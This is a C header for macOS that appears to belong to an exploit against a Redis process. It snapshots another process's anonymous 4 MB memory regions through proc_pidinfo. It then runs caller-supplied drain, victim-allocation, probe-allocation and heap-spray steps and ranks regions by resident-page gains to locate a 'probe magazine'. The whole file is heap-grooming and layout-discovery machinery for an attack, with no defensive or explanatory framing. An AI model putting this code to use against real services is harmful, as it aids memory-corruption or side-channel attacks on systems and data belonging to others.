#ifndef REDIS_LAYOUT_H
#define REDIS_LAYOUT_H

#include <limits.h>
#include <mach/vm_prot.h>
#include <stdint.h>
#include <string.h>
#include <sys/proc_info.h>

#include <libproc.h>

#include "common.h"

#define REDIS_LAYOUT_MAX_REGS 1024
#define REDIS_LAYOUT_MAX_CANDIDATES 32
#define REDIS_LAYOUT_DEFAULT_CANDIDATE_K 15

typedef struct {
  uint64_t addr;
  int resident;
} redis_layout_region_t;

typedef int (*redis_layout_step_fn)(void *opaque, int index);

typedef struct {
  uint64_t addr;
  int step_gain;
  int final_gain;
  int post_gain;
  int final_resident;
  int is_new_region;
  uint64_t trigger_distance;
} redis_layout_candidate_t;

typedef struct {
  uint64_t trigger_magazine;
  uint64_t probe_magazine;
  int trigger_delta;
  int final_gain;
  int runnerup_gain;
  int drains_issued;
  int trigger_candidates;
  int trigger_new_regions;
  int fallback_used;
  int candidate_count;
  redis_layout_candidate_t candidates[REDIS_LAYOUT_MAX_CANDIDATES];
} redis_layout_result_t;

static inline int region_resident_pages(pid_t pid, uint64_t addr) {
  if (pid <= 0 || addr == 0) return -1;

  struct proc_regionwithpathinfo rwpi;
  memset(&rwpi, 0, sizeof(rwpi));

  int ret = proc_pidinfo(pid, PROC_PIDREGIONPATHINFO, addr, &rwpi, sizeof(rwpi));
  if (ret < (int)sizeof(rwpi)) return -1;

  const struct proc_regioninfo *ri = &rwpi.prp_prinfo;
  if (ri->pri_address != addr || ri->pri_size == 0) return -1;
  if ((uint64_t)ri->pri_pages_resident > (ri->pri_size / 4096ULL)) return -1;
  if ((uint64_t)ri->pri_pages_resident > (uint64_t)INT_MAX) return -1;
  return (int)ri->pri_pages_resident;
}

static inline int redis_layout_snapshot_magazines(pid_t pid, redis_layout_region_t *regs, int cap) {
  int n = 0;
  uint64_t addr = 0;
  int use_private = env_get_int("WKDM_LAYOUT_USE_PRIVATE", 0, 0, 1);

  for (;;) {
    struct proc_regionwithpathinfo rwpi;
    int rc = proc_pidinfo(pid, PROC_PIDREGIONPATHINFO, addr, &rwpi, sizeof(rwpi));
    if (rc <= 0) break;

    const struct proc_regioninfo *ri = &rwpi.prp_prinfo;
    int anon = (rwpi.prp_vip.vip_path[0] == '\0');
    int writable = (ri->pri_protection & VM_PROT_WRITE) != 0;

      if (anon && writable &&
          ri->pri_size == 4ULL * 1024ULL * 1024ULL &&
          (ri->pri_address % (4ULL * 1024ULL * 1024ULL)) == 0 &&
          n < cap) {
        regs[n].addr = ri->pri_address;
        regs[n].resident = use_private
          ? (int)ri->pri_private_pages_resident
          : (int)ri->pri_pages_resident;
        n++;
      }

    addr = ri->pri_address + ri->pri_size;
  }

  return n;
}

static inline int redis_layout_find_region(const redis_layout_region_t *regs, int nregs,
                                           uint64_t addr, int *seen_out) {
  for (int i = 0; i < nregs; i++) {
    if (regs[i].addr == addr) {
      if (seen_out) *seen_out = 1;
      return regs[i].resident;
    }
  }

  if (seen_out) *seen_out = 0;
  return 0;
}

static inline int redis_layout_find_addr_slot(const uint64_t *addrs, int naddrs, uint64_t addr) {
  for (int i = 0; i < naddrs; i++) {
    if (addrs[i] == addr) return i;
  }
  return -1;
}

static inline int redis_layout_better_step(int gain_a, int is_new_a, uint64_t addr_a,
                                           int gain_b, int is_new_b, uint64_t addr_b) {
  if (gain_a != gain_b) return gain_a > gain_b;
  if (is_new_a != is_new_b) return is_new_a > is_new_b;
  return addr_a < addr_b;
}

static inline int redis_layout_better_final(const redis_layout_candidate_t *a,
                                            const redis_layout_candidate_t *b) {
  int a_signal = (a->final_gain > 0) || (a->post_gain > 0) || (a->step_gain > 0);
  int b_signal = (b->final_gain > 0) || (b->post_gain > 0) || (b->step_gain > 0);
  if (a_signal != b_signal) return a_signal > b_signal;
  if (a->final_gain != b->final_gain) return a->final_gain > b->final_gain;
  if (a->post_gain != b->post_gain) return a->post_gain > b->post_gain;
  if (a->step_gain != b->step_gain) return a->step_gain > b->step_gain;
  if (a->is_new_region != b->is_new_region) return a->is_new_region > b->is_new_region;
  if (a->final_resident != b->final_resident) return a->final_resident > b->final_resident;
  if (a->trigger_distance != b->trigger_distance) return a->trigger_distance < b->trigger_distance;
  return a->addr < b->addr;
}

static inline void redis_layout_insert_ranked_candidate(redis_layout_candidate_t *cands, int *ncands,
                                                        int cap, const redis_layout_candidate_t *cand) {
  int pos = *ncands;
  while (pos > 0 && redis_layout_better_final(cand, &cands[pos - 1])) pos--;
  if (pos >= cap) return;

  if (*ncands < cap) (*ncands)++;
  for (int i = *ncands - 1; i > pos; i--) cands[i] = cands[i - 1];
  cands[pos] = *cand;
}


static inline int find_probe_magazine(pid_t pid,
                                      redis_layout_step_fn drain_step,
                                      redis_layout_step_fn alloc_victim_step,
                                      redis_layout_step_fn alloc_probe_step,
                                      redis_layout_step_fn post_spray_step,
                                      void *opaque,
                                      redis_layout_result_t *out) {
  redis_layout_region_t initial[REDIS_LAYOUT_MAX_REGS];
  redis_layout_region_t trigger_base[REDIS_LAYOUT_MAX_REGS];
  redis_layout_region_t before[REDIS_LAYOUT_MAX_REGS];
  redis_layout_region_t after[REDIS_LAYOUT_MAX_REGS];
  redis_layout_region_t final[REDIS_LAYOUT_MAX_REGS];
  uint64_t candidate_addrs[REDIS_LAYOUT_MAX_REGS];
  int candidate_step_gains[REDIS_LAYOUT_MAX_REGS];
  int candidate_is_new[REDIS_LAYOUT_MAX_REGS];
  int ncandidate_addrs = 0;
  int nafter = 0;
  int ntrigger_base = 0;

  memset(out, 0, sizeof(*out));
  memset(candidate_addrs, 0, sizeof(candidate_addrs));
  memset(candidate_step_gains, 0, sizeof(candidate_step_gains));
  memset(candidate_is_new, 0, sizeof(candidate_is_new));
  memset(trigger_base, 0, sizeof(trigger_base));

  int max_drains = env_get_int("WKDM_DISCOVERY_MAX_DRAINS", 1000, 1, INT_MAX);
  int extra_drains_min = env_get_int("WKDM_DISCOVERY_EXTRA_DRAINS_MIN", 50, 0, INT_MAX);
  int extra_drains_max = env_get_int("WKDM_DISCOVERY_EXTRA_DRAINS_MAX", max_drains, 0, INT_MAX);
  int extra_drains_factor = env_get_int("WKDM_DISCOVERY_EXTRA_DRAINS_FACTOR", 2, 1, INT_MAX);
  int topk = env_get_int("WKDM_CANDIDATE_K", REDIS_LAYOUT_DEFAULT_CANDIDATE_K, 1, REDIS_LAYOUT_MAX_CANDIDATES);

  int nbefore = redis_layout_snapshot_magazines(pid, before, REDIS_LAYOUT_MAX_REGS);
  if (nbefore <= 0) return -1;
  memcpy(initial, before, (size_t)nbefore * sizeof(before[0]));
  int ninitial = nbefore;

  int triggered = 0;
  int trigger_step = 0;
  int extra_drains = 0;
  for (int drained = 0; drained < max_drains; drained++) {
    if (drain_step(opaque, drained) < 0) return -1;

    nafter = redis_layout_snapshot_magazines(pid, after, REDIS_LAYOUT_MAX_REGS);
    if (nafter <= 0) return -1;

    uint64_t best_addr = 0;
    int best_gain = 0;
    int best_is_new = 0;
    int positive_count = 0;
    int new_count = 0;

    for (int i = 0; i < nafter; i++) {
      int slot = -1;
      int seen_before = 0;
      int prev = redis_layout_find_region(before, nbefore, after[i].addr, &seen_before);
      int gain = after[i].resident - prev;
      if (gain <= 0) continue;

      int is_new = !seen_before;
      slot = redis_layout_find_addr_slot(candidate_addrs, ncandidate_addrs, after[i].addr);
      if (slot < 0 && ncandidate_addrs < REDIS_LAYOUT_MAX_REGS) {
        slot = ncandidate_addrs++;
        candidate_addrs[slot] = after[i].addr;
      }
      if (slot >= 0) {
        candidate_step_gains[slot] += gain;
        if (is_new) candidate_is_new[slot] = 1;
      }
      positive_count++;
      if (is_new) new_count++;

      if (best_addr == 0 || redis_layout_better_step(gain, is_new, after[i].addr,
                                                     best_gain, best_is_new, best_addr)) {
        best_addr = after[i].addr;
        best_gain = gain;
        best_is_new = is_new;
      }
    }

    if (best_addr != 0) {
      if (!triggered) {
        out->trigger_magazine = best_addr;
        out->trigger_delta = best_gain;
        out->drains_issued = drained + 1;
        out->trigger_candidates = positive_count;
        out->trigger_new_regions = new_count;
        triggered = 1;
        trigger_step = drained + 1;
        memcpy(trigger_base, before, (size_t)nbefore * sizeof(before[0]));
        ntrigger_base = nbefore;
        extra_drains = trigger_step * extra_drains_factor;
        if (extra_drains < extra_drains_min) extra_drains = extra_drains_min;
        if (extra_drains_max > 0 && extra_drains > extra_drains_max) extra_drains = extra_drains_max;
      }
    }

    memcpy(before, after, (size_t)nafter * sizeof(after[0]));
    nbefore = nafter;
    if (triggered && drained + 1 >= trigger_step + extra_drains) break;
  }

  if (!triggered) {
    uint64_t fallback_addr = 0;
    int fallback_gain = INT_MIN;
    int fallback_is_new = 0;
    int positive_count = 0;
    int new_count = 0;

    if (nafter <= 0) {
      nafter = nbefore;
      memcpy(after, before, (size_t)nbefore * sizeof(before[0]));
    }

    for (int i = 0; i < nafter; i++) {
      int slot = -1;
      int seen_initial = 0;
      int prev = redis_layout_find_region(initial, ninitial, after[i].addr, &seen_initial);
      int gain = after[i].resident - prev;
      int is_new = !seen_initial;
      if (gain > 0) {
        slot = redis_layout_find_addr_slot(candidate_addrs, ncandidate_addrs, after[i].addr);
        if (slot < 0 && ncandidate_addrs < REDIS_LAYOUT_MAX_REGS) {
          slot = ncandidate_addrs++;
          candidate_addrs[slot] = after[i].addr;
        }
        if (slot >= 0) {
          candidate_step_gains[slot] += gain;
          if (is_new) candidate_is_new[slot] = 1;
        }
        positive_count++;
        if (is_new) new_count++;
      }
      if (fallback_addr == 0 || redis_layout_better_step(gain, is_new, after[i].addr,
                                                         fallback_gain, fallback_is_new, fallback_addr)) {
        fallback_addr = after[i].addr;
        fallback_gain = gain;
        fallback_is_new = is_new;
      }
    }

    out->trigger_magazine = (positive_count > 0) ? fallback_addr : 0;
    out->trigger_delta = (positive_count > 0 && fallback_gain != INT_MIN) ? fallback_gain : 0;
    out->drains_issued = max_drains;
    out->trigger_candidates = positive_count;
    out->trigger_new_regions = new_count;
    out->fallback_used = 1;
    memcpy(trigger_base, initial, (size_t)ninitial * sizeof(initial[0]));
    ntrigger_base = ninitial;
  }

  if (alloc_victim_step(opaque, 0) < 0) return -1;
  if (alloc_probe_step(opaque, 0) < 0) return -1;
  if (post_spray_step(opaque, 0) < 0) return -1;

  int nfinal = redis_layout_snapshot_magazines(pid, final, REDIS_LAYOUT_MAX_REGS);
  if (nfinal <= 0) return -1;

  for (int i = 0; i < nfinal; i++) {
    int seen_trigger_base = 0;
    int slot = redis_layout_find_addr_slot(candidate_addrs, ncandidate_addrs, final[i].addr);
    int base;
    int step;
    redis_layout_candidate_t cand = {
      .addr = final[i].addr,
      .step_gain = (slot >= 0) ? candidate_step_gains[slot] : 0,
      .is_new_region = (slot >= 0) ? candidate_is_new[slot] : 0,
    };
    if (cand.addr == 0) continue;
    base = redis_layout_find_region(trigger_base, ntrigger_base, cand.addr, &seen_trigger_base);
    step = redis_layout_find_region(before, nbefore, cand.addr, NULL);
    cand.final_gain = final[i].resident - base;
    cand.post_gain = final[i].resident - step;
    cand.final_resident = final[i].resident;
    cand.is_new_region = cand.is_new_region || !seen_trigger_base;
    if (out->trigger_magazine != 0) {
      cand.trigger_distance = (cand.addr >= out->trigger_magazine)
                                ? (cand.addr - out->trigger_magazine)
                                : (out->trigger_magazine - cand.addr);
    }
    if (triggered) {
      if (cand.step_gain <= 0 && cand.final_gain <= 0 && cand.post_gain <= 0) continue;
    } else {
      if (cand.final_gain <= 0 && cand.post_gain <= 0 && !cand.is_new_region) continue;
    }
    redis_layout_insert_ranked_candidate(out->candidates, &out->candidate_count, topk, &cand);
  }

  if (out->candidate_count <= 0) return -1;
  out->fallback_used = out->fallback_used || !triggered;
  out->probe_magazine = out->candidates[0].addr;
  out->final_gain = out->candidates[0].final_gain;
  out->runnerup_gain = (out->candidate_count > 1) ? out->candidates[1].final_gain : 0;
  return 0;
}

#endif
